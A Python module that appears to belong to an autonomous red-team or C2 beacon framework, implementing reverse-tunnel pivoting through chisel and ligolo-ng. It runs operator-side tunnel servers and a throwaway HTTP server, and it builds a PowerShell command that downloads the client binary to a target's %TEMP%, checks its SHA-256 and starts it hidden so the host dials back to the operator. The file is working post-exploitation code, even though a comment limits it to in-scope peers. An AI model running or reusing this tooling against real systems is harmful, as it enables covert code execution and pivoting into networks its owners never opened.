"""Reverse-tunnel pivot for the autonomous beacon loop.

A beacon often cannot accept inbound connections (Windows Firewall blocks
arbitrary listeners), so a listener on the beacon is the wrong pivot. This
module flips the direction: the beacon dials out to the operator, and the
operator exposes the routing primitive locally.

Two interchangeable tunnels are supported, tried in order:

1. ``chisel`` - ``chisel server --reverse --socks5`` on the operator and
   ``chisel client ... R:socks`` on the beacon yields a local SOCKS5 proxy
   that proxychains can use.
2. ``ligolo`` - ``proxy`` on the operator and ``agent -connect`` on the
   beacon yields a TUN interface plus routes, for topologies where a SOCKS
   proxy is not enough.

The operator serves the Windows client binaries over a throw-away HTTP
server bound to the C2 address: the binary is copied under a one-time
random name, the URL is only valid for this pivot, and the target verifies
its SHA-256 before executing it (a tampered download is deleted, never
run). The serve directory is removed when the pivot is cleaned up.

Only the operator controls the binaries and the beacon command; nothing
here decides authorization. The caller passes in-scope peers only.
"""

from __future__ import annotations

import atexit
import contextlib
import hashlib
import os
import secrets
import shutil
import signal
import socket
import subprocess
import time
from dataclasses import dataclass, field
from pathlib import Path

PIVOT_DIR = Path("sessions") / "pivot"
BIN_DIR = PIVOT_DIR / "bin"
LOG_DIR = PIVOT_DIR / "log"

CHISEL_LINUX = BIN_DIR / "chisel"
CHISEL_WIN = BIN_DIR / "chisel.exe"
LIGOLO_PROXY = BIN_DIR / "proxy"
LIGOLO_AGENT = BIN_DIR / "ligolo-agent.exe"

DEFAULT_FILE_PORT = 9090
DEFAULT_CHISEL_PORT = 8080
DEFAULT_LIGOLO_PORT = 11601
DEFAULT_SOCKS_PORT = 1080
DEFAULT_READY_TIMEOUT = 45.0
TOOLS = ("chisel", "ligolo")


class PivotError(RuntimeError):
    """Raised when a reverse pivot cannot be prepared or started."""


@dataclass
class PivotHandle:
    """One running reverse pivot.

    Attributes:
        tool: ``chisel`` or ``ligolo``.
        operator_host: Address the beacon dials back to.
        command: Trusted beacon command that starts the client side.
        socks_host: Local SOCKS host for chisel (empty for ligolo).
        socks_port: Local SOCKS port for chisel (0 for ligolo).
        processes: Background operator processes to reap on cleanup.
        log_path: Server log file.
        file_server_port: HTTP port serving the Windows binaries.
        serve_dir: One-time staging directory removed on cleanup.
        log_offset: Log size when the pivot started; readiness only reads
            lines written afterwards.
    """

    tool: str
    operator_host: str
    command: str
    socks_host: str = ""
    socks_port: int = 0
    processes: list[subprocess.Popen] = field(default_factory=list)
    log_path: Path = LOG_DIR / "pivot.log"
    file_server_port: int = DEFAULT_FILE_PORT
    serve_dir: Path | None = None
    log_offset: int = 0

    def ready(self) -> bool:
        """Return True when the tunnel is usable from the operator."""
        if self.tool == "chisel":
            return port_open(self.socks_host or "127.0.0.1", self.socks_port, timeout=1.0)
        return _log_contains(self.log_path, ("agent joined", "session started"), self.log_offset)

    def cleanup(self) -> None:
        """Terminate every background operator process best effort."""
        for process in reversed(self.processes):
            with contextlib.suppress(Exception):
                if process.poll() is None:
                    os.killpg(os.getpgid(process.pid), signal.SIGTERM)
        for process in reversed(self.processes):
            try:
                process.wait(timeout=5)
            except Exception:
                with contextlib.suppress(Exception):
                    os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                with contextlib.suppress(Exception):
                    process.wait(timeout=2)
        self.processes.clear()
        if self.serve_dir is not None:
            with contextlib.suppress(Exception):
                shutil.rmtree(self.serve_dir, ignore_errors=True)
            self.serve_dir = None


def port_open(host: str, port: int, timeout: float = 1.0) -> bool:
    """Return True when a TCP connect succeeds."""
    if not host or not port:
        return False
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True
    except OSError:
        return False


def _log_contains(path: Path, needles: tuple[str, ...], offset: int = 0) -> bool:
    """Return True when the log holds a needle after ``offset`` bytes.

    Reading from an offset keeps an append-only log from a previous run
    from reporting a tunnel as ready before the new client joined.
    """
    try:
        with Path(path).open("r", encoding="utf-8", errors="ignore") as handle:
            handle.seek(max(0, int(offset)))
            text = handle.read().lower()
    except OSError:
        return False
    return any(needle in text for needle in needles)


def _free_port(preferred: int) -> int:
    """Return *preferred* when free, else the next free port."""
    for candidate in range(preferred, preferred + 20):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.bind(("0.0.0.0", candidate))
            except OSError:
                continue
            return candidate
    raise PivotError(f"no free port near {preferred}")


def tool_paths() -> dict[str, Path]:
    """Return the required operator/Windows binaries for every tool."""
    return {
        "chisel_linux": CHISEL_LINUX,
        "chisel_windows": CHISEL_WIN,
        "ligolo_proxy": LIGOLO_PROXY,
        "ligolo_agent_windows": LIGOLO_AGENT,
    }


def available_tools() -> list[str]:
    """Return the tunnels whose binaries are present, in preference order."""
    tools: list[str] = []
    if CHISEL_LINUX.is_file() and CHISEL_WIN.is_file():
        tools.append("chisel")
    if LIGOLO_PROXY.is_file() and LIGOLO_AGENT.is_file():
        tools.append("ligolo")
    return tools


def _spawn(argv: list[str], log_path: Path) -> subprocess.Popen:
    log_path.parent.mkdir(parents=True, exist_ok=True)
    log = open(log_path, "ab", buffering=0)
    try:
        process = subprocess.Popen(
            argv,
            stdin=subprocess.DEVNULL,
            stdout=log,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )
    finally:
        log.close()
    return process


def _start_file_server(directory: Path, port: int, log_path: Path, bind_host: str) -> subprocess.Popen:
    directory.mkdir(parents=True, exist_ok=True)
    return _spawn(
        [
            shutil.which("python3") or "python3",
            "-m",
            "http.server",
            str(port),
            "--bind",
            bind_host,
            "--directory",
            str(directory),
        ],
        log_path,
    )


def _start_file_server_verified(
    directory: Path,
    port: int,
    log_dir: Path,
    bind_host: str,
) -> tuple[subprocess.Popen, int]:
    """Start the file server, retrying when the port was stolen meanwhile.

    ``_free_port`` probes then releases the port, so another process can
    claim it before ``http.server`` binds. The server process is the
    authority: a dead child means the bind failed, so the next free port
    is tried (bounded).

    Args:
        directory: Directory to serve.
        port: First candidate port.
        log_dir: Directory for the per-port server logs.
        bind_host: Host the server binds.

    Returns:
        ``(process, port)`` of the last attempt.
    """
    process = None
    for _ in range(5):
        log_path = Path(log_dir) / f"fileserver_{port}.log"
        process = _start_file_server(directory, port, log_path, bind_host)
        time.sleep(0.2)
        if process.poll() is None:
            return process, port
        port = _free_port(port + 1)
    return process, port


def _file_url(operator_host: str, port: int, name: str) -> str:
    return f"http://{operator_host}:{port}/{name}"


def _powershell_fetch(url: str, local: str, arguments: str = "", sha256: str = "") -> str:
    """Build a PowerShell fetch-and-run line, verifying the download digest.

    Args:
        url: HTTP URL serving the binary for this pivot only.
        local: Local file name under ``%TEMP%``.
        arguments: Arguments passed to the started process.
        sha256: Expected SHA-256 of the binary; empty keeps legacy
            behaviour (no verification).

    Returns:
        The PowerShell command string.
    """
    target = f"$env:TEMP\\{local}"
    run = f"Start-Process {target} -WindowStyle Hidden"
    if arguments:
        run += f" '{arguments}'"
    verify = ""
    if sha256:
        verify = (
            f"$h=(certutil -hashfile {target} SHA256 | "
            "Where-Object { ($_ -replace ' ','') -match '^[0-9a-fA-F]{64}$' }) -replace ' ',''; "
            f"if($h.ToLower() -ne '{sha256.lower()}'){{Remove-Item -Force {target};exit 1}}; "
        )
    return (
        'powershell -NoP -Command "'
        f"Invoke-WebRequest -UseBasicParsing -Uri '{url}' -OutFile {target}; "
        f"{verify}{run}"
        '"'
    )


def chisel_command(
    operator_host: str,
    file_port: int,
    tunnel_port: int,
    url_name: str = "chisel.exe",
    sha256: str = "",
) -> str:
    """Build the trusted beacon command that starts the chisel client."""
    return _powershell_fetch(
        _file_url(operator_host, file_port, url_name),
        "chisel.exe",
        f"client {operator_host}:{tunnel_port} R:socks",
        sha256=sha256,
    )


def ligolo_command(
    operator_host: str,
    file_port: int,
    tunnel_port: int,
    url_name: str = "ligolo-agent.exe",
    sha256: str = "",
) -> str:
    """Build the trusted beacon command that starts the ligolo agent."""
    return _powershell_fetch(
        _file_url(operator_host, file_port, url_name),
        "ligolo-agent.exe",
        f"-connect {operator_host}:{tunnel_port} -ignore-cert",
        sha256=sha256,
    )


def _stage_client_binary(binary: Path, prefix: str) -> tuple[Path, str, str]:
    """Copy one client binary under a one-time name and hash it.

    A pivot URL is valid for exactly one pivot: the random name is
    unknowable before the command is queued and the serve directory is
    deleted when the pivot is cleaned up.

    Args:
        binary: Operator-side client binary.
        prefix: URL name prefix (``chisel`` or ``ligolo``).

    Returns:
        ``(serve_dir, url_name, sha256_hex)``.
    """
    serve_dir = PIVOT_DIR / "serve" / secrets.token_hex(8)
    serve_dir.mkdir(parents=True, exist_ok=True)
    url_name = f"{prefix}_{secrets.token_hex(8)}.exe"
    staged = serve_dir / url_name
    shutil.copy2(binary, staged)
    digest = hashlib.sha256(staged.read_bytes()).hexdigest()
    return serve_dir, url_name, digest


def _track(handle: PivotHandle) -> PivotHandle:
    """Register crash-time cleanup for one started pivot."""
    atexit.register(handle.cleanup)
    return handle


def start(
    tool: str,
    operator_host: str,
    *,
    sessions_dir: Path = Path("sessions"),
    file_port: int = DEFAULT_FILE_PORT,
    tunnel_port: int = 0,
    socks_port: int = DEFAULT_SOCKS_PORT,
) -> PivotHandle:
    """Start one reverse pivot on the operator and return its handle.

    Args:
        tool: ``chisel`` or ``ligolo``.
        operator_host: Address the beacon dials back to.
        sessions_dir: Sessions directory (unused, kept for symmetry).
        file_port: HTTP port serving the Windows binaries.
        tunnel_port: Tunnel port; 0 picks the tool default.
        socks_port: Local SOCKS port for chisel.

    Returns:
        A running :class:`PivotHandle`.

    Raises:
        PivotError: When the tool is unknown or its binaries are missing.
    """
    if tool not in TOOLS:
        raise PivotError(f"unknown pivot tool {tool!r}")
    if tool == "chisel" and not (CHISEL_LINUX.is_file() and CHISEL_WIN.is_file()):
        raise PivotError("chisel binaries missing (run the pivot bootstrap)")
    if tool == "ligolo" and not (LIGOLO_PROXY.is_file() and LIGOLO_AGENT.is_file()):
        raise PivotError("ligolo binaries missing (run the pivot bootstrap)")

    LOG_DIR.mkdir(parents=True, exist_ok=True)
    BIN_DIR.mkdir(parents=True, exist_ok=True)
    file_port = _free_port(file_port)
    host = str(operator_host or "").strip()
    if not host:
        raise PivotError("operator host is empty")

    serve_dir, url_name, digest = _stage_client_binary(
        CHISEL_WIN if tool == "chisel" else LIGOLO_AGENT,
        "chisel" if tool == "chisel" else "ligolo",
    )
    file_server, file_port = _start_file_server_verified(serve_dir, file_port, LOG_DIR, host)
    processes = [file_server]
    if tool == "chisel":
        port = _free_port(tunnel_port or DEFAULT_CHISEL_PORT)
        log_path = LOG_DIR / f"chisel_{port}.log"
        processes.append(
            _spawn(
                [
                    str(CHISEL_LINUX),
                    "server",
                    "--reverse",
                    "--socks5",
                    "--host",
                    host,
                    "--port",
                    str(port),
                ],
                log_path,
            )
        )
        return _track(
            PivotHandle(
                tool="chisel",
                operator_host=host,
                command=chisel_command(host, file_port, port, url_name=url_name, sha256=digest),
                socks_host="127.0.0.1",
                socks_port=socks_port,
                processes=processes,
                log_path=log_path,
                file_server_port=file_port,
                serve_dir=serve_dir,
            )
        )
    port = _free_port(tunnel_port or DEFAULT_LIGOLO_PORT)
    log_path = LOG_DIR / f"ligolo_{port}.log"
    log_offset = log_path.stat().st_size if log_path.exists() else 0
    processes.append(
        _spawn(
            [
                str(LIGOLO_PROXY),
                "-daemon",
                "-selfcert",
                "-config",
                str(PIVOT_DIR / "ligolo-ng.yaml"),
                "-selfcert-cache",
                str(PIVOT_DIR / "selfcerts"),
                "-laddr",
                f"{host}:{port}",
            ],
            log_path,
        )
    )
    return _track(
        PivotHandle(
            tool="ligolo",
            operator_host=host,
            command=ligolo_command(host, file_port, port, url_name=url_name, sha256=digest),
            processes=processes,
            log_path=log_path,
            file_server_port=file_port,
            serve_dir=serve_dir,
            log_offset=log_offset,
        )
    )


def start_with_fallback(
    operator_host: str,
    *,
    preferred: str = "chisel",
    wait: float = DEFAULT_READY_TIMEOUT,
    poll: float = 1.5,
) -> PivotHandle:
    """Start the preferred tunnel, advancing only when the beacon has not joined.

    Args:
        operator_host: Address the beacon dials back to.
        preferred: First tool to try (``chisel`` or ``ligolo``).
        wait: Max seconds to wait for the client to join.
        poll: Seconds between readiness checks.

    Returns:
        The first ready handle; when none join, the last handle is returned
        with ``ready()`` still false so the caller can decide.

    Raises:
        PivotError: When no tool binaries are available or all starts fail.
    """
    order = available_tools()
    if not order:
        raise PivotError("no pivot binaries available")
    if preferred in order:
        order.remove(preferred)
        order.insert(0, preferred)
    handle: PivotHandle | None = None
    for tool in order:
        handle = start(tool, operator_host)
        deadline = time.time() + wait
        while time.time() < deadline:
            if handle.ready():
                return handle
            time.sleep(poll)
        handle.cleanup()
    if handle is None:
        raise PivotError("no pivot could be started")
    return handle


__all__ = [
    "BIN_DIR",
    "DEFAULT_CHISEL_PORT",
    "DEFAULT_FILE_PORT",
    "DEFAULT_LIGOLO_PORT",
    "DEFAULT_SOCKS_PORT",
    "PivotError",
    "PivotHandle",
    "available_tools",
    "chisel_command",
    "ligolo_command",
    "port_open",
    "start",
    "start_with_fallback",
    "tool_paths",
]
